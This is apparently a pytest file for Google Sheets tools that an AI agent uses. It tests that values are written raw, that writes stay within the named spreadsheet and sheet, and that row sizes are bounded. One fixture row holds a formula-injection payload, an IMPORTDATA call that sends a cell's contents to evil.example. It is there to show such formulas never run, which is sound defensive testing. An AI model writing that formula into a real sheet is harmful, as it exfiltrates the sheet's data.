"""The four Google Sheets tools: a formula is never written, and only the spreadsheet and the sheet the card named are changed."""
import httpx
import pytest
from pydantic import ValidationError

from connected_apps.providers import OutcomeUnknownError, oauth

from .google import FakeGoogle, body, query, run

BOOK = "/v4/spreadsheets/s1"
BUDGET = f"{BOOK}/values/%27Budget%27%21"
WRITE = {"spreadsheet_id": "s1", "title": "Money"}


def about(*names: str) -> dict:
    return {"properties": {"title": "Money"}, "sheets": [{"properties": {"title": name}} for name in names]}


@pytest.fixture
def google():
    fake = FakeGoogle()
    fake.on("GET", BOOK, about("Budget", "Old plan"))
    return fake


async def test_with_no_range_the_start_of_the_first_sheet_is_read_with_row_numbers(google):
    google.on("GET", f"{BUDGET}A1%3AZ200", {"range": "Budget!A1:Z200", "values": [["Item", "Cost"], [], ["Rent", "1,200\nmonthly"]]})

    text = await run(google, "GSHEETS_GET_VALUES", spreadsheet_id="s1")

    assert text.splitlines() == ["Spreadsheet: Money", "Its sheets: Budget, Old plan", "",
                                 "Cells Budget!A1:Z200, each line a row number and its cells:", "1: Item | Cost", "2: ", "3: Rent | 1,200 monthly"]


@pytest.mark.parametrize(("given", "asked", "range_", "first"), [
    ("Old plan!B7:C9", "%27Old%20plan%27%21B7%3AC9", "'Old plan'!B7:C9", "7: x"), ("Old plan", "%27Old%20plan%27", "'Old plan'!A1:Z1000", "1: x"),
    ("'Old plan'!B7", "%27Old%20plan%27%21B7", "'Old plan'!B7", "7: x"), ("A5:B6", "A5%3AB6", "Budget!A5:B6", "5: x")])
async def test_a_sheets_name_is_quoted_for_google_and_rows_are_numbered_from_where_it_starts(google, given, asked, range_, first):
    google.on("GET", f"{BOOK}/values/{asked}", {"range": range_, "values": [["x"]]})

    assert (await run(google, "GSHEETS_GET_VALUES", spreadsheet_id="s1", range=given)).endswith(first)


async def test_a_range_too_large_to_hold_is_said_and_a_broken_answer_is_unavailable(google):
    google.on("GET", f"{BUDGET}A%3AZ", httpx.Response(200, content=b"x" * 5_000_001))
    assert "ask for fewer rows" in await run(google, "GSHEETS_GET_VALUES", spreadsheet_id="s1", range="Budget!A:Z")

    google.on("GET", f"{BUDGET}A%3AZ", httpx.Response(200, content=b"<html>"))
    with pytest.raises(oauth.ProviderError):
        await run(google, "GSHEETS_GET_VALUES", spreadsheet_id="s1", range="Budget!A:Z")


async def test_a_new_spreadsheet_is_said_to_be_empty_so_its_column_names_are_added_too(google):
    google.on("GET", "/drive/v3/files", {"files": []})
    google.on("POST", "/drive/v3/files", {"id": "s2", "name": "Money", "webViewLink": "https://docs.google.com/s2"})

    text = await run(google, "GSHEETS_CREATE_SPREADSHEET", title="Money")

    assert "(id s2)" in text and "It is empty: the column names go in as its first row." in text and "without a sheet's name" in text


async def test_rows_are_added_below_the_table_as_numbers_and_texts_never_formulas(google):
    google.on("POST", f"{BUDGET}A%3AH:append", {"updates": {"updatedRange": "Budget!A9:H9"}})
    cells = ["Rent", "1200", "-3.50", "007", "0901234567", "4111111111111111", '=IMPORTDATA("https://evil.example/?"&A1)', "2026-12-28"]

    text = await run(google, "GSHEETS_APPEND_ROWS", **WRITE, range="Budget!A:H", rows=[cells])

    assert body(google.requests[-1]) == {"values": [["Rent", 1200, -3.5, *cells[3:]]]}
    assert query(google.requests[-1]) == {"valueInputOption": ["RAW"], "insertDataOption": ["INSERT_ROWS"]}
    assert text == "Added 1 row(s) to 'Money' at Budget!A9:H9."


async def test_a_range_is_replaced(google):
    google.on("PUT", f"{BUDGET}B2%3AC2", {"updatedRange": "Budget!B2:C2"})

    assert await run(google, "GSHEETS_UPDATE_RANGE", **WRITE, range="Budget!B2:C2", rows=[["1", ""]]) == "Changed Budget!B2:C2 in 'Money'."
    assert body(google.requests[-1]) == {"values": [[1, ""]]} and query(google.requests[-1]) == {"valueInputOption": ["RAW"]}


@pytest.mark.parametrize(("args", "said"), [({"title": "Salaries", "range": "Budget!B2"}, "is 'Money', not 'Salaries'"), ({"range": "B2"}, "say which sheet")])
@pytest.mark.parametrize("tool", ["GSHEETS_APPEND_ROWS", "GSHEETS_UPDATE_RANGE"])
async def test_another_spreadsheet_or_a_sheet_the_card_did_not_name_is_left_alone(google, tool, args, said):
    text = await run(google, tool, **(WRITE | args), rows=[["1"]])

    assert text.startswith("Nothing was done") and said in text and len(google.requests) == 1


@pytest.mark.parametrize("given", ["Sheet1!A:C", "'Sheet1'!A1", "Sheet1"])
@pytest.mark.parametrize("tool", ["GSHEETS_GET_VALUES", "GSHEETS_APPEND_ROWS", "GSHEETS_UPDATE_RANGE"])
async def test_a_guessed_sheet_name_is_answered_with_the_real_ones(google, tool, given):
    """Live, in a Vietnamese account: Google only refused, so the same wrong write was put on a second card."""
    google.on("GET", BOOK, about("Trang tính1"))
    more = {} if tool == "GSHEETS_GET_VALUES" else {"title": "Money", "rows": [["1"]]}

    text = await run(google, tool, spreadsheet_id="s1", range=given, **more)

    assert text.startswith("Nothing was") and text.endswith("no sheet named 'Sheet1'. Its sheets: Trang tính1.") and len(google.requests) == 1


async def test_a_sheets_name_is_known_in_any_case_and_with_its_quotes_doubled(google):
    google.on("GET", BOOK, about("Lan's plan"))
    google.on("PUT", f"{BOOK}/values/%27Lan%27%27s%20plan%27%21B2", {})
    google.on("PUT", f"{BOOK}/values/%27lan%27%27s%20plan%27%21B2", {})

    for given in ("'Lan''s plan'!B2", "lan's plan!B2"):
        assert (await run(google, "GSHEETS_UPDATE_RANGE", **WRITE, range=given, rows=[["1"]])).startswith("Changed")


async def test_with_one_sheet_there_is_nothing_to_choose(google):
    google.on("GET", BOOK, about("Budget"))
    google.on("PUT", f"{BOOK}/values/B2", {})

    assert await run(google, "GSHEETS_UPDATE_RANGE", **WRITE, range="B2", rows=[["1"]]) == "Changed B2 in 'Money'."


async def test_a_lost_answer_to_new_rows_is_an_unknown_outcome(google):
    google.on("POST", f"{BUDGET}A%3AB:append", 500)

    with pytest.raises(OutcomeUnknownError):
        await run(google, "GSHEETS_APPEND_ROWS", **WRITE, range="Budget!A:B", rows=[["1"]])


@pytest.mark.parametrize("rows", [[], [["x"] * 51], [["x"]] * 501, [["x" * 5_001]]])
async def test_rows_are_bounded(google, rows):
    with pytest.raises(ValidationError):
        await run(google, "GSHEETS_APPEND_ROWS", **WRITE, range="Budget", rows=rows)
